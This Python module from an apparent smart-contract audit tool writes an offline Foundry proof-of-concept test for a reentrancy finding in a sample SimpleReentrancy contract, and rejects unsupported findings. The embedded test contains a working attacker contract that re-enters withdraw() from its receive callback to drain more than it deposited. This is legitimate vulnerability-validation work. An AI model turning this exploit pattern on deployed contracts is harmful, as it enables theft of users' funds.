from __future__ import annotations

import re
from pathlib import Path
from typing import Any

from analysis.sandbox import HARDENED_FOUNDRY_TOML, validate_solidity_input

FOUNDRY_CONFIG = HARDENED_FOUNDRY_TOML

REENTRANCY_TEST = r"""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../src/SimpleReentrancy.sol";

interface Vm {
    function deal(address account, uint256 newBalance) external;
}

contract ReentrantAttacker {
    SimpleReentrancy public immutable target;
    uint256 private reentryCount;

    constructor(SimpleReentrancy target_) {
        target = target_;
    }

    function depositToTarget() external payable {
        target.deposit{value: msg.value}();
    }

    function attack() external {
        target.withdraw();
    }

    receive() external payable {
        if (reentryCount == 0) {
            reentryCount = 1;
            target.withdraw();
        }
    }
}

contract PoCReentrancyTest {
    Vm private constant vm =
        Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    function test_ReentrancyDrainsMoreThanDeposited() public {
        uint256 attackerBalance = _runExploit(10 ether);

        require(
            attackerBalance == 2 ether,
            "Expected attacker to withdraw twice"
        );
    }

    function testFuzz_ReentrancyDrainsMoreThanDeposited(
        uint96 victimSeed
    ) public {
        uint256 victimDeposit =
            2 ether + (uint256(victimSeed) % 8 ether);

        uint256 attackerBalance = _runExploit(victimDeposit);

        require(
            attackerBalance == 2 ether,
            "Reentrancy exploit did not extract twice"
        );
    }

    function _runExploit(
        uint256 victimDeposit
    ) private returns (uint256) {
        SimpleReentrancy target = new SimpleReentrancy();
        ReentrantAttacker attacker = new ReentrantAttacker(target);

        // Seed the vulnerable contract with a victim's funds.
        vm.deal(address(this), victimDeposit);
        target.deposit{value: victimDeposit}();

        // The attacker deposits 1 ETH.
        // The test contract pays the attacker's initial deposit.
        vm.deal(address(this), 1 ether);
        attacker.depositToTarget{value: 1 ether}();

        // One withdrawal recursively triggers a second withdrawal.
        attacker.attack();

        require(
            address(target).balance == victimDeposit - 1 ether,
            "Unexpected remaining vault balance"
        );

        return address(attacker).balance;
    }
}
"""


def synthesize_poc(
    source_code: str,
    finding: dict[str, Any],
    output_dir: str | Path,
) -> dict[str, Any]:
    """Generate an offline Foundry PoC for the supported sample reentrancy case.

    This is a deterministic template, not live LLM-generated Solidity.
    Unsupported findings are rejected instead of receiving a misleading PoC.
    """
    if not isinstance(finding, dict):
        raise TypeError("finding must be a dictionary")

    validate_solidity_input(source_code)

    severity = str(finding.get("severity", "")).strip()
    if severity not in {"Critical", "High"}:
        return {
            "generated": False,
            "reason": "PoC generation is restricted to Critical or High findings.",
        }

    identity = (
        f"{finding.get('id', '')} {finding.get('title', '')}"
    ).lower()
    if "reentrancy" not in identity and "swc-107" not in identity:
        return {
            "generated": False,
            "reason": "No supported reentrancy finding was identified.",
        }

    required_patterns = (
        r"\bcontract\s+SimpleReentrancy\b",
        r"\bfunction\s+withdraw\s*\(",
        r"\.call\s*\{\s*value\s*:\s*bal\s*\}",
        r"balances\s*\[\s*msg\.sender\s*\]\s*=\s*0",
    )
    if not all(re.search(pattern, source_code) for pattern in required_patterns):
        return {
            "generated": False,
            "reason": (
                "The source does not match the supported SimpleReentrancy "
                "sample template. No generic exploit was fabricated."
            ),
        }

    project_dir = Path(output_dir)
    source_dir = project_dir / "src"
    test_dir = project_dir / "test"
    source_dir.mkdir(parents=True, exist_ok=True)
    test_dir.mkdir(parents=True, exist_ok=True)

    (source_dir / "SimpleReentrancy.sol").write_text(
        source_code, encoding="utf-8"
    )
    (test_dir / "PoCReentrancy.t.sol").write_text(
        REENTRANCY_TEST, encoding="utf-8"
    )
    (project_dir / "foundry.toml").write_text(
        FOUNDRY_CONFIG, encoding="utf-8"
    )

    return {
        "generated": True,
        "generator": "offline-deterministic-template",
        "live_llm_used": False,
        "project_dir": str(project_dir),
        "test_path": "test/PoCReentrancy.t.sol",
        "source_path": "src/SimpleReentrancy.sol",
        "finding_id": finding.get("id"),
        "description": (
            "The attacker deposits 1 ETH and recursively calls withdraw "
            "during its receive callback. The test checks whether the "
            "attacker receives more than its original deposit."
        ),
    }
